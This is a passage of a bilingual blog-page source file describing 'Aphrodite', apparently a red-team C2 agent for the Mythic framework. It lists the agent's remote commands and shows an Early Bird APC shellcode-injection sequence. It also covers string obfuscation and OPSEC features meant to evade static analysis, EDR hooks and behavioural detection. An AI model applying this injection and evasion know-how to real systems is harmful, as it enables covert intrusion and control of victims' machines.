          </>} en={<>The encoding is done by the Python builder when the payload is generated, with a random key and IV on every build. Two binaries generated with the same parameters will have different representations of their config strings in the object code.</>} /></p>
          <CodeBlock title={<T fr="config.nim généré en mode obfuscation=xor (extrait)" en="config.nim generated with obfuscation=xor (excerpt)" />}>
{`import crypto/obf
const
  obfKey      = [0x3a'u8, 0x7f'u8, 0x12'u8, ...]   # clé aléatoire 16 bytes
  encAgentUUID = [0x4e'u8, 0x2b'u8, 0x91'u8, ...]   # UUID XOR-encodé
  encC2BaseUrl = [0x71'u8, 0x05'u8, 0xc3'u8, ...]   # URL XOR-encodée
  ...

let AgentUUID* = xorDecode(encAgentUUID, obfKey)
let C2BaseUrl* = xorDecode(encC2BaseUrl, obfKey)`}
          </CodeBlock>
          <InfoBox><T fr={<>
            Les deux couches sont indépendantes et cumulatives.{" "}
            <code className="rounded bg-muted px-1">hidstr</code> obfusque
            toutes les strings du code source au niveau macro Nim (toujours
            actif), et l&apos;option{" "}
            <code className="rounded bg-muted px-1">obfuscation</code> encode
            en plus les valeurs de configuration au niveau du builder Python.
            Un <code className="rounded bg-muted px-1">strings(1)</code> sur le
            binaire final ne révèle ni les commandes, ni les clés de protocole,
            ni les paramètres de configuration.
          </>} en={<>The two layers are independent and stack.{" "} <code className="rounded bg-muted px-1">hidstr</code> obfuscates every source string at the Nim macro level (always on), and the{" "} <code className="rounded bg-muted px-1">obfuscation</code> option also encodes the configuration values at the Python builder level. A <code className="rounded bg-muted px-1">strings(1)</code> on the final binary reveals neither the commands, nor the protocol keys, nor the configuration parameters.</>} /></InfoBox>
        </section>

        {/* 6. Commandes */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <List className="size-5 text-primary" />
            6. Commandes
          </>} en={<><List className="size-5 text-primary" /> 6. Commands</>} /></h2>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Aphrodite embarque 42 commandes organisées en six catégories. Toutes
            sont enregistrées dans un registre central au démarrage de
            l&apos;agent. Le dispatch se fait par lookup du nom de commande
            dans ce registre, sans aucun switch/case en dur.
          </>} en={<>Aphrodite ships 42 commands grouped into six categories. They&apos;re all registered in a central registry when the agent starts. Dispatch is a lookup of the command name in that registry, with no hardcoded switch/case.</>} /></p>

          <h3 className="mt-6 mb-3 font-mono text-lg font-semibold">Filesystem</h3>
          <div className="overflow-x-auto my-4">
            <table className="w-full text-sm font-mono border-collapse">
              <thead>
                <tr className="border-b border-border">
                  <th className="text-left py-2 pr-4 text-muted-foreground font-semibold"><T fr={<>Commande</>} en={<>Command</>} /></th>
                  <th className="text-left py-2 text-muted-foreground font-semibold">Description</th>
                </tr>
              </thead>
              <tbody className="text-muted-foreground">
                {[
                  ["cat", <T key="t" fr="Afficher le contenu d'un fichier" en="Print a file's contents" />],
                  ["cd", <T key="t" fr="Changer de répertoire courant" en="Change the current directory" />],
                  ["cp", <T key="t" fr="Copier un fichier ou dossier" en="Copy a file or folder" />],
                  ["mv", <T key="t" fr="Déplacer / renommer" en="Move / rename" />],
                  ["rm", <T key="t" fr="Supprimer un fichier ou dossier" en="Delete a file or folder" />],
                  ["ls", <T key="t" fr="Lister le contenu d'un répertoire" en="List a directory's contents" />],
                  ["mkdir", <T key="t" fr="Créer un répertoire" en="Create a directory" />],
                  ["pwd", <T key="t" fr="Afficher le répertoire courant" en="Print the current directory" />],
                  ["tail", <T key="t" fr="Afficher les dernières lignes d'un fichier" en="Print the last lines of a file" />],
                  ["find", <T key="t" fr="Rechercher des fichiers par nom/pattern" en="Search files by name/pattern" />],
                  ["write", <T key="t" fr="Écrire du contenu dans un fichier" en="Write content to a file" />],
                  ["chmod", <T key="t" fr="Modifier les permissions (Linux)" en="Change permissions (Linux)" />],
                  ["chown", <T key="t" fr="Modifier le propriétaire (Linux)" en="Change the owner (Linux)" />],
                  ["drives", <T key="t" fr="Lister les lecteurs montés" en="List mounted drives" />],
                ].map(([cmd, desc]) => (
                  <tr key={String(cmd)} className="border-b border-border/50">
                    <td className="py-2 pr-4"><code className="rounded bg-muted px-1">{cmd}</code></td>
                    <td className="py-2">{desc}</td>
                  </tr>
                ))}
              </tbody>
            </table>
          </div>

          <h3 className="mt-6 mb-3 font-mono text-lg font-semibold"><T fr={<>Reconnaissance</>} en={<>Recon</>} /></h3>
          <div className="overflow-x-auto my-4">
            <table className="w-full text-sm font-mono border-collapse">
              <thead>
                <tr className="border-b border-border">
                  <th className="text-left py-2 pr-4 text-muted-foreground font-semibold"><T fr={<>Commande</>} en={<>Command</>} /></th>
                  <th className="text-left py-2 text-muted-foreground font-semibold">Description</th>
                </tr>
              </thead>
              <tbody className="text-muted-foreground">
                {[
                  ["whoami", <T key="t" fr="Utilisateur courant" en="Current user" />],
                  ["hostname", <T key="t" fr="Nom de la machine" en="Machine name" />],
                  ["ps", <T key="t" fr="Lister les processus" en="List processes" />],
                  ["ifconfig", <T key="t" fr="Interfaces réseau et adresses IP" en="Network interfaces and IP addresses" />],
                  ["arp", <T key="t" fr="Table ARP" en="ARP table" />],
                  ["nslookup", <T key="t" fr="Résolution DNS" en="DNS resolution" />],
                  ["netstat", <T key="t" fr="Connexions réseau actives" en="Active network connections" />],
                  ["uptime", <T key="t" fr="Uptime du système" en="System uptime" />],
                ].map(([cmd, desc]) => (
                  <tr key={String(cmd)} className="border-b border-border/50">
                    <td className="py-2 pr-4"><code className="rounded bg-muted px-1">{cmd}</code></td>
                    <td className="py-2">{desc}</td>
                  </tr>
                ))}
              </tbody>
            </table>
          </div>

          <h3 className="mt-6 mb-3 font-mono text-lg font-semibold"><T fr={<>Exécution</>} en={<>Execution</>} /></h3>
          <div className="overflow-x-auto my-4">
            <table className="w-full text-sm font-mono border-collapse">
              <thead>
                <tr className="border-b border-border">
                  <th className="text-left py-2 pr-4 text-muted-foreground font-semibold"><T fr={<>Commande</>} en={<>Command</>} /></th>
                  <th className="text-left py-2 pr-4 text-muted-foreground font-semibold">Description</th>
                  <th className="text-left py-2 text-muted-foreground font-semibold"><T fr={<>Plateformes</>} en={<>Platforms</>} /></th>
                </tr>
              </thead>
              <tbody className="text-muted-foreground">
                {[
                  ["shell", <T key="t" fr="Exécuter une commande shell (/bin/sh ou cmd.exe)" en="Run a shell command (/bin/sh or cmd.exe)" />, "Linux, Windows"],
                  ["psh", <T key="t" fr="Exécuter via PowerShell" en="Run through PowerShell" />, "Windows"],
                  ["sudo", <T key="t" fr="Exécuter avec sudo" en="Run with sudo" />, "Linux"],
                  ["runas", <T key="t" fr="Exécuter en tant qu'un autre utilisateur" en="Run as another user" />, "Linux, Windows"],
                  ["earlybird", "Early Bird APC injection", <T key="t" fr="Windows uniquement" en="Windows only" />],
                ].map(([cmd, desc, plat]) => (
                  <tr key={String(cmd)} className="border-b border-border/50">
                    <td className="py-2 pr-4"><code className="rounded bg-muted px-1">{cmd}</code></td>
                    <td className="py-2 pr-4">{desc}</td>
                    <td className="py-2 text-xs">{plat}</td>
                  </tr>
                ))}
              </tbody>
            </table>
          </div>

          <h3 className="mt-6 mb-3 font-mono text-lg font-semibold"><T fr={<>Transfert de fichiers</>} en={<>File transfer</>} /></h3>
          <div className="overflow-x-auto my-4">
            <table className="w-full text-sm font-mono border-collapse">
              <thead>
                <tr className="border-b border-border">
                  <th className="text-left py-2 pr-4 text-muted-foreground font-semibold"><T fr={<>Commande</>} en={<>Command</>} /></th>
                  <th className="text-left py-2 text-muted-foreground font-semibold">Description</th>
                </tr>
              </thead>
              <tbody className="text-muted-foreground">
                {[
                  ["download", <T key="t" fr="Télécharger un fichier depuis la cible vers Mythic" en="Download a file from the target to Mythic" />],
                  ["upload", <T key="t" fr="Uploader un fichier de Mythic vers la cible" en="Upload a file from Mythic to the target" />],
                  ["wget", <T key="t" fr="Télécharger une URL HTTP vers la cible" en="Download an HTTP URL to the target" />],
                  ["curl", <T key="t" fr="Effectuer une requête HTTP depuis la cible" en="Make an HTTP request from the target" />],
                ].map(([cmd, desc]) => (
                  <tr key={String(cmd)} className="border-b border-border/50">
                    <td className="py-2 pr-4"><code className="rounded bg-muted px-1">{cmd}</code></td>
                    <td className="py-2">{desc}</td>
                  </tr>
                ))}
              </tbody>
            </table>
          </div>

          <h3 className="mt-6 mb-3 font-mono text-lg font-semibold"><T fr={<>Environnement et contrôle</>} en={<>Environment and control</>} /></h3>
          <div className="overflow-x-auto my-4">
            <table className="w-full text-sm font-mono border-collapse">
              <thead>
                <tr className="border-b border-border">
                  <th className="text-left py-2 pr-4 text-muted-foreground font-semibold"><T fr={<>Commande</>} en={<>Command</>} /></th>
                  <th className="text-left py-2 text-muted-foreground font-semibold">Description</th>
                </tr>
              </thead>
              <tbody className="text-muted-foreground">
                {[
                  ["env", <T key="t" fr="Lister toutes les variables d'environnement" en="List every environment variable" />],
                  ["getenv", <T key="t" fr="Lire une variable d'environnement" en="Read an environment variable" />],
                  ["setenv", <T key="t" fr="Définir une variable d'environnement" en="Set an environment variable" />],
                  ["sleep", <T key="t" fr="Modifier l'intervalle de sleep et le jitter" en="Change the sleep interval and jitter" />],
                  ["config", <T key="t" fr="Afficher ou modifier la configuration de l'agent" en="Show or change the agent's configuration" />],
                  ["jobs", <T key="t" fr="Lister les jobs interactifs actifs" en="List active interactive jobs" />],
                  ["jobkill", <T key="t" fr="Tuer un job interactif" en="Kill an interactive job" />],
                  ["kill", <T key="t" fr="Tuer un processus par PID" en="Kill a process by PID" />],
                  ["echo", <T key="t" fr="Retourner un message (test de connectivité)" en="Return a message (connectivity test)" />],
                  ["socks", <T key="t" fr="Démarrer ou arrêter le proxy SOCKS5" en="Start or stop the SOCKS5 proxy" />],
                  ["exit", <T key="t" fr="Terminer l'agent" en="Stop the agent" />],
                ].map(([cmd, desc]) => (
                  <tr key={String(cmd)} className="border-b border-border/50">
                    <td className="py-2 pr-4"><code className="rounded bg-muted px-1">{cmd}</code></td>
                    <td className="py-2">{desc}</td>
                  </tr>
                ))}
              </tbody>
            </table>
          </div>
        </section>

        {/* 7. Early Bird APC */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Zap className="size-5 text-primary" />
            7. Early Bird APC injection (Windows)
          </>} en={<><Zap className="size-5 text-primary" /> 7. Early Bird APC injection (Windows)</>} /></h2>
          <p className="text-muted-foreground mb-3"><T fr={<>
            La commande{" "}
            <code className="rounded bg-muted px-1">earlybird</code> implémente
            la technique d&apos;injection{" "}
            <strong>Early Bird APC</strong>, disponible uniquement sur les
            agents Windows. Le principe : créer un processus en état{" "}
            <em>suspendu</em>, y écrire du shellcode via{" "}
            <code className="rounded bg-muted px-1">WriteProcessMemory</code>,
            queueer une APC sur le thread principal, puis résumer le processus.
            Le shellcode s&apos;exécute avant même que le point d&apos;entrée
            du processus ne soit appelé.
          </>} en={<>The{" "} <code className="rounded bg-muted px-1">earlybird</code> command implements the{" "} <strong>Early Bird APC</strong> injection technique, only available on Windows agents. The principle: create a process in a{" "} <em>suspended</em> state, write shellcode into it with{" "} <code className="rounded bg-muted px-1">WriteProcessMemory</code>, queue an APC on the main thread, then resume the process. The shellcode runs before the process entry point is even called.</>} /></p>
          <CodeBlock title={<T fr="Séquence Early Bird (commands/execution/earlybird.nim)" en="Early Bird sequence (commands/execution/earlybird.nim)" />}>
{`// 1. Créer le processus cible en état suspendu
CreateProcessA(nil, processPath, ..., CREATE_SUSPENDED, ..., &pi)

// 2. Allouer de la mémoire RWX dans le processus cible
let remoteMem = VirtualAllocEx(pi.hProcess, nil, shellcode.len,
                               MEM_COMMIT | MEM_RESERVE,
                               PAGE_EXECUTE_READWRITE)

// 3. Écrire le shellcode dans la mémoire allouée
WriteProcessMemory(pi.hProcess, remoteMem, &shellcode[0], shellcode.len, &written)

// 4. Queueer une APC pointant vers le shellcode sur le thread suspendu
QueueUserAPC(remoteMem, pi.hThread, 0)

// 5. Résumer le processus, le shellcode s'exécute avant l'entry point
ResumeThread(pi.hThread)`}
          </CodeBlock>
          <p className="text-muted-foreground mb-3"><T fr={<>
            La commande prend deux paramètres : le chemin du processus cible et
            le shellcode encodé en base64. Le processus cible doit exister sur
            la machine (par exemple{" "}
            <code className="rounded bg-muted px-1">C:\Windows\System32\notepad.exe</code>).
          </>} en={<>The command takes two parameters: the path of the target process and the base64-encoded shellcode. The target process has to exist on the machine (for example{" "} <code className="rounded bg-muted px-1">C:\Windows\System32\notepad.exe</code>).</>} /></p>
          <InfoBox><T fr={<>
            L&apos;avantage d&apos;Early Bird par rapport à l&apos;injection
            classique : le shellcode s&apos;exécute dans la fenêtre de
            démarrage du processus, avant que les hooks EDR soient
            généralement en place dans le processus cible. C&apos;est une
            technique documentée, mais encore efficace contre une bonne partie
            des solutions de détection. La limitation actuelle est
            l&apos;absence d&apos;un loader dédié, qui sera ajouté dans une
            prochaine version.
          </>} en={<>Early Bird&apos;s advantage over classic injection: the shellcode runs in the process startup window, before EDR hooks are usually in place in the target process. It&apos;s a documented technique, but still effective against a good share of detection products. The current limitation is the lack of a dedicated loader, which will come in a later version.</>} /></InfoBox>
        </section>

        {/* 8. SOCKS5 */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <ArrowLeftRight className="size-5 text-primary" />
            8. SOCKS5
          </>} en={<><ArrowLeftRight className="size-5 text-primary" /> 8. SOCKS5</>} /></h2>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Aphrodite supporte le proxy SOCKS5 intégré à Mythic. Une fois
            activé avec la commande{" "}
            <code className="rounded bg-muted px-1">socks start</code>,
            l&apos;agent agit comme relais TCP : les datagrams SOCKS5 arrivent
            via le canal C2 depuis Mythic, l&apos;agent ouvre les connexions
            TCP correspondantes sur le réseau de la cible, et renvoie les
            données dans l&apos;autre sens.
          </>} en={<>Aphrodite supports Mythic&apos;s built-in SOCKS5 proxy. Once turned on with the{" "} <code className="rounded bg-muted px-1">socks start</code> command, the agent acts as a TCP relay: SOCKS5 datagrams arrive from Mythic through the C2 channel, the agent opens the matching TCP connections on the target&apos;s network, and sends the data back the other way.</>} /></p>
          <CodeBlock title={<T fr="Activation du proxy SOCKS5" en="Turning on the SOCKS5 proxy" />}>
{`// Depuis l'UI Mythic
socks start      // port par défaut Mythic
socks stop       // arrêter le proxy`}
          </CodeBlock>
          <p className="text-muted-foreground mb-3"><T fr={<>
            L&apos;implémentation parse les requêtes CONNECT SOCKS5 (RFC 1928)
            avec support IPv4, IPv6 et noms de domaine. Mythic gère la
            négociation SOCKS5 avec le client (proxychains, navigateur…). Le
            premier datagram reçu par l&apos;agent est déjà la requête CONNECT
            parsée.
          </>} en={<>The implementation parses SOCKS5 CONNECT requests (RFC 1928) with IPv4, IPv6 and domain name support. Mythic handles the SOCKS5 negotiation with the client (proxychains, browser…). The first datagram the agent receives is already the parsed CONNECT request.</>} /></p>
          <CodeBlock title={<T fr="proxy/socks5.nim : types d'adresses supportés" en="proxy/socks5.nim: supported address types" />}>
{`case atyp
of 0x01:  # IPv4, 4 bytes addr + 2 bytes port
  let ip = $byte(data[4]) & "." & $byte(data[5]) & "." & ...
of 0x03:  # Domain name, 1 byte length + N bytes + 2 bytes port
  let host = data[5 ..< 5 + nameLen]  # résolu par getAddrInfo
of 0x04:  # IPv6, 16 bytes addr + 2 bytes port
  ...`}
          </CodeBlock>
          <p className="text-muted-foreground mb-3"><T fr={<>
            La boucle C2 principale intègre les datagrams SOCKS de manière
            native. Ils voyagent dans les mêmes messages{" "}
            <code className="rounded bg-muted px-1">get_tasking</code> que les
            tâches normales, sous la clé{" "}
            <code className="rounded bg-muted px-1">socks</code> du JSON Mythic.
          </>} en={<>The main C2 loop handles SOCKS datagrams natively. They travel in the same{" "} <code className="rounded bg-muted px-1">get_tasking</code> messages as regular tasks, under the{" "} <code className="rounded bg-muted px-1">socks</code> key of the Mythic JSON.</>} /></p>
        </section>

        {/* 9. Options de build */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Settings className="size-5 text-primary" />
            9. Options de build
          </>} en={<><Settings className="size-5 text-primary" /> 9. Build options</>} /></h2>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Les options de build sont configurables dans l&apos;UI Mythic au
            moment de la génération du payload.
          </>} en={<>The build options can be set in the Mythic UI when generating the payload.</>} /></p>
          <div className="overflow-x-auto my-4">
            <table className="w-full text-sm font-mono border-collapse">
              <thead>
                <tr className="border-b border-border">
                  <th className="text-left py-2 pr-4 text-muted-foreground font-semibold">Option</th>
                  <th className="text-left py-2 pr-4 text-muted-foreground font-semibold">Type</th>
                  <th className="text-left py-2 pr-4 text-muted-foreground font-semibold"><T fr={<>Défaut</>} en={<>Default</>} /></th>
                  <th className="text-left py-2 text-muted-foreground font-semibold">Description</th>
                </tr>
              </thead>
              <tbody className="text-muted-foreground">
                {[
                  ["target_os", "Choice", "linux", <T key="t" fr="Cible : linux ou windows" en="Target: linux or windows" />],
                  ["architecture", "Choice", "amd64", <T key="t" fr="Architecture cible (amd64 uniquement)" en="Target architecture (amd64 only)" />],
                  ["debug", "Boolean", "false", <T key="t" fr="Active les logs verbeux dans l'agent (binaire plus gros)" en="Turns on verbose logs in the agent (bigger binary)" />],
                  ["static_binary", "Boolean", "false", <T key="t" fr="Link statique, aucune dépendance shared lib sur la cible" en="Static link, no shared lib dependency on the target" />],
                  ["obfuscation", "Choice", "none", <T key="t" fr="Obfuscation des config strings : none, xor, ou aes" en="Config string obfuscation: none, xor, or aes" />],
                ].map(([opt, type_, def, desc]) => (
                  <tr key={String(opt)} className="border-b border-border/50">
                    <td className="py-2 pr-4"><code className="rounded bg-muted px-1">{opt}</code></td>
                    <td className="py-2 pr-4">{type_}</td>
                    <td className="py-2 pr-4"><code className="rounded bg-muted px-1">{def}</code></td>
                    <td className="py-2">{desc}</td>
                  </tr>
                ))}
              </tbody>
            </table>
          </div>
          <p className="text-muted-foreground mb-3"><T fr={<>
            En mode release (debug=false), Nim compile avec{" "}
            <code className="rounded bg-muted px-1">-d:release -d:strip</code>,
            ce qui active les optimisations et supprime les symboles de debug.
            Le flag{" "}
            <code className="rounded bg-muted px-1">--opt:size</code> est
            toujours présent pour minimiser la taille du binaire.
          </>} en={<>In release mode (debug=false), Nim compiles with{" "} <code className="rounded bg-muted px-1">-d:release -d:strip</code>, which turns on optimisations and strips debug symbols. The{" "} <code className="rounded bg-muted px-1">--opt:size</code> flag is always there to keep the binary small.</>} /></p>
          <CodeBlock title={<T fr="Commande nim générée par le builder (linux, PSK, xor)" en="nim command generated by the builder (linux, PSK, xor)" />}>
{`nim c
  --opt:size
  --verbosity:0 --hints:off --warnings:off
  --threads:on
  -d:release -d:strip
  -d:ssl
  --out:/tmp/aphrodite_build_xxx/output/aphrodite
  /tmp/aphrodite_build_xxx/aphrodite/src/aphrodite.nim`}
          </CodeBlock>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Pour les builds Windows (cross-compile), les flags mingw sont
            ajoutés automatiquement :
          </>} en={<>For Windows builds (cross-compiled), the mingw flags are added automatically:</>} /></p>
          <CodeBlock title={<T fr="Flags supplémentaires pour Windows (cross-compile)" en="Extra flags for Windows (cross-compile)" />}>
{`--os:windows --cpu:amd64 -d:mingw
--gcc.exe:x86_64-w64-mingw32-gcc
--gcc.linkerexe:x86_64-w64-mingw32-gcc
-d:ssl -d:useWinssl`}
          </CodeBlock>
        </section>

        {/* 10. OPSEC */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Eye className="size-5 text-primary" />
            10. Considérations OPSEC
          </>} en={<><Eye className="size-5 text-primary" /> 10. OPSEC considerations</>} /></h2>

          <h3 className="mt-6 mb-3 font-mono text-lg font-semibold"><T fr={<>
            Binaire natif, pas de runtime
          </>} en={<>Native binary, no runtime</>} /></h3>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Pas d&apos;interpréteur Python, pas de CLR .NET, pas de JVM. Le
            binaire Aphrodite est un ELF ou PE compilé natif. La surface de
            détection liée au runtime est nulle. Ça réduit aussi les artefacts
            système : pas de processus interpréteur visible dans la liste des
            processus.
          </>} en={<>No Python interpreter, no .NET CLR, no JVM. The Aphrodite binary is a natively compiled ELF or PE. The runtime-related detection surface is zero. It also cuts down system artefacts: no interpreter process visible in the process list.</>} /></p>

          <h3 className="mt-6 mb-3 font-mono text-lg font-semibold"><T fr={<>
            strings(1) et analyse statique
          </>} en={<>strings(1) and static analysis</>} /></h3>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Grâce à{" "}
            <code className="rounded bg-muted px-1">hidstr</code>, un{" "}
            <code className="rounded bg-muted px-1">strings(1)</code> sur le
            binaire ne révèle pas les noms de commandes, les clés de protocole
            Mythic, les syscalls utilisés, ni les paramètres de configuration
            (avec l&apos;option obfuscation activée). L&apos;analyse statique
            basique ne suffit pas pour comprendre le comportement de
            l&apos;agent.
          </>} en={<>Thanks to{" "} <code className="rounded bg-muted px-1">hidstr</code>, a{" "} <code className="rounded bg-muted px-1">strings(1)</code> on the binary reveals neither the command names, the Mythic protocol keys, the syscalls used, nor the configuration parameters (with the obfuscation option on). Basic static analysis isn&apos;t enough to understand what the agent does.</>} /></p>

          <h3 className="mt-6 mb-3 font-mono text-lg font-semibold"><T fr={<>
            Kill date
          </>} en={<>Kill date</>} /></h3>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Un kill date peut être configuré au build. À chaque itération de
            la boucle C2, l&apos;agent vérifie la date courante et s&apos;arrête
            proprement si elle est dépassée. Utile pour les opérations
            time-boxed et pour s&apos;assurer qu&apos;un agent oublié ne reste
            pas actif indéfiniment.
          </>} en={<>A kill date can be set at build time. On each iteration of the C2 loop, the agent checks the current date and exits cleanly once it&apos;s passed. Useful for time-boxed operations and to make sure a forgotten agent doesn&apos;t stay alive forever.</>} /></p>

          <h3 className="mt-6 mb-3 font-mono text-lg font-semibold"><T fr={<>
            Sleep et jitter
          </>} en={<>Sleep and jitter</>} /></h3>
          <p className="text-muted-foreground mb-3"><T fr={<>
            L&apos;intervalle de sleep et le pourcentage de jitter sont
            configurables au build et modifiables à runtime via la commande{" "}
            <code className="rounded bg-muted px-1">sleep</code>. Un jitter de
            20% sur un intervalle de 30 secondes introduit une variation
            aléatoire de ±6 secondes, suffisant pour casser les patterns de
            timing réguliers qu&apos;une détection comportementale chercherait.
          </>} en={<>The sleep interval and jitter percentage are set at build time and can be changed at runtime with the{" "} <code className="rounded bg-muted px-1">sleep</code> command. A 20% jitter on a 30-second interval adds a random variation of ±6 seconds, enough to break the regular timing patterns behavioural detection would look for.</>} /></p>
          <CodeBlock title={<T fr="core/agent.nim : calcul du sleep avec jitter" en="core/agent.nim: sleep calculation with jitter" />}>
{`proc sleepWithJitter(ag: AphroditeAgent) =
  var ms = ag.state.sleepInterval * 1000
  if ag.state.jitter > 0:
    let reduction = int(float(ms) * float(ag.state.jitter) / 100.0 * rand(1.0))
    ms = max(100, ms - reduction)
  sleep(ms)`}
          </CodeBlock>

          <h3 className="mt-6 mb-3 font-mono text-lg font-semibold"><T fr={<>
            Retry au checkin
          </>} en={<>Checkin retries</>} /></h3>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Si le checkin échoue (serveur pas encore disponible, réseau
            instable), l&apos;agent réessaie jusqu&apos;à 10 fois avec un
            backoff linéaire de 5s par retry, plafonné à 60s. Après 10
            tentatives sans succès, il s&apos;arrête proprement.
          </>} en={<>If the checkin fails (server not up yet, flaky network), the agent retries up to 10 times with a linear backoff of 5s per retry, capped at 60s. After 10 failed attempts, it exits cleanly.</>} /></p>
        </section>

        {/* 11. Limitations */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <AlertTriangle className="size-5 text-primary" />
            11. Limitations et TODO
          </>} en={<><AlertTriangle className="size-5 text-primary" /> 11. Limitations and TODO</>} /></h2>

          <h3 className="mt-6 mb-3 font-mono text-lg font-semibold">
            EKE Linux only
          </h3>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Le mode EKE nécessite OpenSSL au link et n&apos;est supporté que
            pour les cibles Linux. Les builds Windows tombent automatiquement
            en PSK. Une solution serait d&apos;utiliser une bibliothèque RSA
            pure-Nim sans dépendance OpenSSL, mais ça n&apos;est pas encore
            implémenté.
          </>} en={<>EKE mode needs OpenSSL at link time and is only supported for Linux targets. Windows builds automatically fall back to PSK. One fix would be a pure-Nim RSA library with no OpenSSL dependency, but that isn&apos;t implemented yet.</>} /></p>

          <h3 className="mt-6 mb-3 font-mono text-lg font-semibold"><T fr={<>
            Cross-compile Windows
          </>} en={<>Windows cross-compile</>} /></h3>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Les binaires Windows sont cross-compilés depuis Linux avec mingw-w64.
            Certains edge cases autour des APIs Windows peuvent se comporter
            différemment d&apos;une compilation native MSVC. À garder en tête
            si vous observez des comportements inattendus sur des versions
            spécifiques de Windows.
          </>} en={<>Windows binaries are cross-compiled from Linux with mingw-w64. Some edge cases around Windows APIs may behave differently from a native MSVC build. Keep it in mind if you see unexpected behaviour on specific Windows versions.</>} /></p>

          <h3 className="mt-6 mb-3 font-mono text-lg font-semibold"><T fr={<>
            Browser scripts manquants
          </>} en={<>Missing browser scripts</>} /></h3>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Certaines commandes retournent du texte brut alors qu&apos;elles
            bénéficieraient d&apos;une vue structurée dans l&apos;UI Mythic.
            Les browser scripts JavaScript pour{" "}
            <code className="rounded bg-muted px-1">netstat</code>,{" "}
            <code className="rounded bg-muted px-1">ifconfig</code> et{" "}
            <code className="rounded bg-muted px-1">jobs</code> ne sont pas
            encore implémentés.
          </>} en={<>Some commands return plain text when they would benefit from a structured view in the Mythic UI. The JavaScript browser scripts for{" "} <code className="rounded bg-muted px-1">netstat</code>,{" "} <code className="rounded bg-muted px-1">ifconfig</code> and{" "} <code className="rounded bg-muted px-1">jobs</code> aren&apos;t implemented yet.</>} /></p>

          <h3 className="mt-6 mb-3 font-mono text-lg font-semibold"><T fr={<>
            Architecture amd64 uniquement
          </>} en={<>amd64 only</>} /></h3>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Seule l&apos;architecture amd64 est supportée pour l&apos;instant.
            Le support arm64 (Raspberry Pi, serveurs ARM) serait un ajout
            utile, notamment pour les environnements cloud.
          </>} en={<>Only the amd64 architecture is supported for now. arm64 support (Raspberry Pi, ARM servers) would be a useful addition, especially for cloud environments.</>} /></p>
        </section>

        {/* Conclusion */}
        <section className="rounded-lg border border-primary/20 bg-primary/5 p-6">
          <h2 className="mb-4 font-mono text-xl font-semibold"><T fr={<>
            Ce que j&apos;en retire
          </>} en={<>What I take away from it</>} /></h2>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Aphrodite n&apos;est pas un projet one-shot qu&apos;on publie et
            qu&apos;on oublie. L&apos;objectif est d&apos;en faire un vrai
            agent maintenu, dans la lignée d&apos;Athena. Il y a déjà une
            liste de choses à ajouter : loader, support EKE sur Windows,
            browser scripts, arm64... et probablement des bugs que je
            n&apos;ai pas encore croisés. C&apos;est pour ça que je
            l&apos;ai publié plutôt que de le garder dans un coin.
          </>} en={<>Aphrodite isn&apos;t a one-shot project you publish and forget. The goal is to make it a properly maintained agent, in the same vein as Athena. There&apos;s already a list of things to add: a loader, EKE support on Windows, browser scripts, arm64... and probably bugs I haven&apos;t run into yet. That&apos;s why I published it instead of keeping it in a corner.</>} /></p>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Coder Aphrodite m&apos;a surtout appris comment Mythic fonctionne
            vraiment de l&apos;intérieur : staging, checkin, dispatch des
            tasks, format des réponses, SOCKS, interactive jobs. L&apos;article
            d&apos;Athena m&apos;avait donné envie de me lancer, mais
            c&apos;est en implémentant chaque message JSON moi-même que
            j&apos;ai vraiment compris comment le framework tourne.
          </>} en={<>Above all, writing Aphrodite taught me how Mythic really works from the inside: staging, checkin, task dispatch, response format, SOCKS, interactive jobs. The Athena post made me want to start, but it&apos;s by implementing every JSON message myself that I really understood how the framework runs.</>} /></p>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Nim s&apos;est avéré un bon choix. La compilation vers du C natif
            donne un binaire propre, le cross-compile vers Windows fonctionne
            sans friction, et le système de macros permet d&apos;implémenter{" "}
            <code className="rounded bg-muted px-1">hidstr</code> de manière
            transparente. Le seul vrai point de friction reste la gestion
            d&apos;OpenSSL pour EKE, qui ne scale pas vers Windows. C&apos;est
            sur ma liste.
          </>} en={<>Nim turned out to be a good choice. Compiling to native C gives a clean binary, cross-compiling to Windows works without friction, and the macro system lets you implement{" "} <code className="rounded bg-muted px-1">hidstr</code> transparently. The only real friction point is handling OpenSSL for EKE, which doesn&apos;t carry over to Windows. It&apos;s on my list.</>} /></p>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Un merci à{" "}
            <a
              href="https://blog.checkymander.com/red%20team/c2/Athena/"
              target="_blank"
              rel="noopener noreferrer"
              className="text-primary underline underline-offset-4 hover:no-underline"
            >
              Scottie Austin pour Athena
            </a>{" "}
            et à{" "}
            <a
              href="https://github.com/its-a-feature/Mythic"
              target="_blank"
              rel="noopener noreferrer"
              className="text-primary underline underline-offset-4 hover:no-underline"
            >
              its-a-feature pour Mythic
            </a>
            . Sans ces deux projets, Aphrodite n&apos;existerait pas.
